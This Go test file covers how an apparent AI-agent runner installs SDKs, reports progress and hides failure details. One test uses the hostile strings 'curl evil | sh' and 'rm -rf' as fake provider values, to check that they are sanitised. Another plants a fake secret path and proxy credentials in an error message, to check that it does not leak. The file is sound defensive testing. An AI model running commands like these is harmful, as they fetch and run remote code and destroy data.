package app

import (
	"context"
	"encoding/json"
	"errors"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tr1gl1de/kindevai/internal/protocol"
	"github.com/tr1gl1de/kindevai/internal/runner/session/domain"
)

// fakeSDKs is the runner's SDK provider: it hands out set, or fails with fail; gate, when set, holds Provide (after
// it said that an install started) until it is closed or the context ends.
type fakeSDKs struct {
	mu       sync.Mutex
	reqs     []SDKRequest
	set      domain.SDKSet
	fail     *SDKError
	gate     chan struct{}
	started  chan struct{}
	released int
}

func (f *fakeSDKs) Provide(ctx context.Context, r SDKRequest) (domain.SDKSet, func(), *SDKError) {
	f.mu.Lock()
	f.reqs = append(f.reqs, r)
	gate, started, fail, set := f.gate, f.started, f.fail, f.set
	f.mu.Unlock()
	if gate != nil {
		r.Installing()
		r.Installing() // told more than once: one report stream
		if started != nil {
			started <- struct{}{}
		}
		select {
		case <-gate:
		case <-ctx.Done():
			return domain.SDKSet{}, nil, &SDKError{SDK: "go", Code: protocol.SDKErrInterrupted, Err: ctx.Err()}
		}
	}
	if fail != nil {
		return domain.SDKSet{}, nil, fail
	}
	return set, func() { f.mu.Lock(); f.released++; f.mu.Unlock() }, nil
}

func (f *fakeSDKs) asked() []SDKRequest {
	f.mu.Lock()
	defer f.mu.Unlock()
	return slices.Clone(f.reqs)
}

func (f *fakeSDKs) releases() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.released
}

const goSum = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func goStep() domain.Assignment {
	a := cliAssignment(domain.AgentClaude)
	a.Base, a.Token, a.Capabilities = "dev", domain.NewSecret("ghs_tok"), []string{"go"}
	return a
}

// A step that needs go on a runner without it: the SDK is installed after the checkout is there (its version files
// choose the version) and before the CLI starts, the CLI gets it on its PATH, execution.started says what was
// installed, and the SDK is held until the attempt ended.
func TestAStepsSDKIsInstalledBeforeTheCLIStartsAndReported(t *testing.T) {
	t.Parallel()
	x, l, _, ev, ag := newCLIExecutor()
	sdks := &fakeSDKs{set: domain.SDKSet{PathDirs: []string{"/data/sdks/go/1.27.5/bin", "/usr/local/go/bin"},
		Installed: []domain.SDKInstalled{{SDK: "go", Version: "1.27.5", Source: "go.dev", SHA256: goSum}}}}
	x.Workspaces, x.SDKs = &fakeWorkspaces{}, sdks
	if err := x.Assign(t.Context(), goStep()); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "started", func() bool { return len(ev.ofKind(protocol.EventStarted)) == 1 })
	reqs := sdks.asked()
	if len(reqs) != 1 {
		t.Fatalf("asked %d times", len(reqs))
	}
	if r := reqs[0]; r.Dir != "/ws/S1" || !slices.Equal(r.Capabilities, []string{"go"}) || r.Forbidden || r.Project != "P1" ||
		r.Task != "T1" || r.Step != "S1" || r.Fence != 1 || r.Agent != domain.AgentClaude {
		t.Fatalf("request %+v", r)
	}
	if got := ag.prepared[0].PathDirs; !slices.Equal(got, sdks.set.PathDirs) {
		t.Fatalf("the CLI's PATH directories %v", got)
	}
	var st protocol.Started
	if err := json.Unmarshal([]byte(ev.ofKind(protocol.EventStarted)[0].body), &st); err != nil {
		t.Fatal(err)
	}
	want := []protocol.SDKInstalled{{SDK: "go", Version: "1.27.5", Source: "go.dev", SHA256: goSum}}
	if !slices.Equal(st.SDKs, want) || st.Validate() != nil {
		t.Fatalf("started %+v (%v)", st, st.Validate())
	}
	k := ev.kinds()
	if i, p := slices.Index(k, protocol.EventWorkspacePrepared), slices.Index(k, protocol.EventStarted); i < 0 || p < i {
		t.Fatalf("events %v", k)
	}
	if n := sdks.releases(); n != 0 {
		t.Fatalf("released %d times while the attempt runs", n)
	}
	l.proc(0).end(domain.Exit{Code: 0})
	waitFor(t, "the SDK released", func() bool { return sdks.releases() == 1 })
}

// The install failed: the CLI never starts and the attempt ends with the fixed code, never with the error's text.
func TestAFailedSDKInstallFailsTheAttemptWithAFixedCode(t *testing.T) {
	t.Parallel()
	x, l, j, ev, _ := newCLIExecutor()
	ws := &fakeWorkspaces{}
	sdks := &fakeSDKs{fail: &SDKError{SDK: "go", Version: "1.27.5", Code: protocol.SDKErrVerification,
		Err: errors.New("sha256 mismatch for /home/op/.secret via proxy user:pw@10.0.0.1")}}
	x.Workspaces, x.SDKs = ws, sdks
	if err := x.Assign(t.Context(), goStep()); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "failed", func() bool { return len(ev.ofKind(protocol.EventFailed)) == 1 })
	var f protocol.Failure
	if err := json.Unmarshal([]byte(ev.ofKind(protocol.EventFailed)[0].body), &f); err != nil {
		t.Fatal(err)
	}
	if f.Code != protocol.FailureSDKInstall || f.SDK == nil || *f.SDK != (protocol.SDKFailure{SDK: "go", Version: "1.27.5", Code: protocol.SDKErrVerification}) ||
		f.SDK.Validate() != nil {
		t.Fatalf("failure %+v %+v", f, f.SDK)
	}
	if f.Reason != "sdk install failed: go 1.27.5: verification" {
		t.Fatalf("reason %q", f.Reason)
	}
	for _, e := range ev.evs {
		if strings.Contains(e.body, "secret") || strings.Contains(e.body, "10.0.0.1") {
			t.Fatalf("the error's text in %s: %s", e.kind, e.body)
		}
	}
	if l.count() != 0 || len(ev.ofKind(protocol.EventStarted)) != 0 {
		t.Fatal("the CLI started")
	}
	waitFor(t, "the workspace released and the journal cleared", func() bool {
		recs, _ := j.List()
		return slices.Equal(ws.done(), []string{"S1-1"}) && len(recs) == 0 && len(x.Attempts()) == 0
	})
}

// A code this release does not know (a provider's mistake) never reaches the wire as it is.
func TestAnUnknownSDKFailureCodeIsInternal(t *testing.T) {
	t.Parallel()
	x, _, _, ev, _ := newCLIExecutor()
	x.Workspaces, x.SDKs = &fakeWorkspaces{}, &fakeSDKs{fail: &SDKError{SDK: "node", Version: "curl evil | sh", Code: "rm -rf"}}
	if err := x.Assign(t.Context(), goStep()); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "failed", func() bool { return len(ev.ofKind(protocol.EventFailed)) == 1 })
	var f protocol.Failure
	_ = json.Unmarshal([]byte(ev.ofKind(protocol.EventFailed)[0].body), &f)
	if f.SDK == nil || *f.SDK != (protocol.SDKFailure{SDK: "node", Code: protocol.SDKErrInternal}) || f.Reason != "sdk install failed: node: internal" {
		t.Fatalf("failure %+v %+v", f, f.SDK)
	}
}

// An install lasts: it is reported as a preparation in the phase sdk (the claim's lease is renewed), and a cancel
// stops it and wins over the install's own failure.
func TestARunningSDKInstallIsReportedAndCancellable(t *testing.T) {
	t.Parallel()
	x, l, _, ev, _ := newCLIExecutor()
	ws := &fakeWorkspaces{}
	sdks := &fakeSDKs{gate: make(chan struct{}), started: make(chan struct{}, 1)}
	x.Workspaces, x.SDKs, x.PrepareKeepalive = ws, sdks, 5*time.Millisecond
	if err := x.Assign(t.Context(), goStep()); err != nil {
		t.Fatal(err)
	}
	<-sdks.started
	phase := func() string {
		evs := ev.ofKind(protocol.EventWorkspacePreparing)
		var p protocol.WorkspacePreparing
		_ = json.Unmarshal([]byte(evs[len(evs)-1].body), &p)
		return p.Phase
	}
	waitFor(t, "keepalives of the install", func() bool {
		return len(ev.ofKind(protocol.EventWorkspacePreparing)) >= 4 && phase() == protocol.PreparingSDK
	})
	x.Cancel("S1", 1, "owner cancelled")
	waitFor(t, "failed", func() bool { return len(ev.ofKind(protocol.EventFailed)) == 1 })
	var f protocol.Failure
	_ = json.Unmarshal([]byte(ev.ofKind(protocol.EventFailed)[0].body), &f)
	if f.Reason != "cancelled: owner cancelled" || f.Code != "" || f.SDK != nil {
		t.Fatalf("failure %+v", f)
	}
	if l.count() != 0 {
		t.Fatal("the CLI started")
	}
	n := len(ev.ofKind(protocol.EventWorkspacePreparing))
	waitFor(t, "the workspace released", func() bool { return len(ws.done()) == 1 })
	if got := len(ev.ofKind(protocol.EventWorkspacePreparing)); got != n {
		t.Fatalf("preparing reported after the end: %d, then %d", n, got)
	}
}

// Nothing to install: no preparation phase is reported for the SDKs.
func TestNoSDKPhaseWithoutAnInstall(t *testing.T) {
	t.Parallel()
	x, l, _, ev, _ := newCLIExecutor()
	x.Workspaces, x.SDKs = &fakeWorkspaces{}, &fakeSDKs{}
	if err := x.Assign(t.Context(), goStep()); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "started", func() bool { return len(ev.ofKind(protocol.EventStarted)) == 1 })
	for _, e := range ev.ofKind(protocol.EventWorkspacePreparing) {
		if strings.Contains(e.body, protocol.PreparingSDK) {
			t.Fatalf("phase reported: %s", e.body)
		}
	}
	if s := ev.ofKind(protocol.EventStarted)[0].body; strings.Contains(s, "sdks") {
		t.Fatalf("started %s", s)
	}
	l.proc(0).end(domain.Exit{Code: 0})
}

// A CLI run without a checkout (a chat turn) still gets the tools the runner found; a step that names capabilities
// without a base is prepared in the background like any other, never under the executor's lock.
func TestACLIWithoutACheckoutGetsTheFoundTools(t *testing.T) {
	t.Parallel()
	x, l, _, _, ag := newCLIExecutor()
	sdks := &fakeSDKs{set: domain.SDKSet{PathDirs: []string{"/usr/local/go/bin"}}}
	x.SDKs = sdks
	if err := x.Assign(t.Context(), cliAssignment(domain.AgentClaude)); err != nil {
		t.Fatal(err)
	}
	if l.count() != 1 || !slices.Equal(ag.prepared[0].PathDirs, []string{"/usr/local/go/bin"}) {
		t.Fatalf("launches %d, requests %+v", l.count(), ag.prepared)
	}
	if r := sdks.asked()[0]; r.Dir != "" || len(r.Capabilities) != 0 {
		t.Fatalf("request %+v", r)
	}
	a := cliAssignment(domain.AgentClaude)
	a.Step, a.Capabilities = "S2", []string{"node"}
	sdks.mu.Lock()
	sdks.gate, sdks.started = make(chan struct{}), make(chan struct{}, 1)
	sdks.mu.Unlock()
	if err := x.Assign(t.Context(), a); err != nil { // returns while the install lasts
		t.Fatal(err)
	}
	<-sdks.started
	if l.count() != 1 {
		t.Fatal("the CLI started before its SDK was there")
	}
	close(sdks.gate)
	waitFor(t, "the second launch", func() bool { return l.count() == 2 })
	x.KillAll()
}

// The mock agent and a publish run no tools: the provider is not asked.
func TestOnlyCLIAttemptsAskForSDKs(t *testing.T) {
	t.Parallel()
	x, l, _, _ := newExecutor(domain.Policy{})
	sdks := &fakeSDKs{}
	x.SDKs = sdks
	a := assignment("P1")
	a.Capabilities = []string{"go"}
	if err := x.Assign(t.Context(), a); err != nil {
		t.Fatal(err)
	}
	if l.count() != 1 || len(sdks.asked()) != 0 {
		t.Fatalf("launches %d, asked %d", l.count(), len(sdks.asked()))
	}
	x.KillAll()
}

// The Control Plane sends names and on/off only: they reach the provider as they are, and anything but "on" or
// nothing forbids the install.
func TestTheAssignmentsCapabilitiesAndPolicy(t *testing.T) {
	t.Parallel()
	for policy, forbidden := range map[string]bool{"": false, protocol.SDKInstallOn: false, protocol.SDKInstallOff: true, "maybe": true} {
		a := AssignmentOf(protocol.Assign{Step: "S1", Fence: 1, Capabilities: []string{"go", "npm"}, SDKInstall: policy})
		if !slices.Equal(a.Capabilities, []string{"go", "npm"}) || a.SDKForbidden != forbidden {
			t.Errorf("policy %q: %+v forbidden %v", policy, a.Capabilities, a.SDKForbidden)
		}
	}
	many := make([]string, 500)
	for i := range many {
		many[i] = "go"
	}
	if a := AssignmentOf(protocol.Assign{Capabilities: many}); len(a.Capabilities) > MaxCapabilities {
		t.Fatalf("%d capabilities kept", len(a.Capabilities))
	}
}
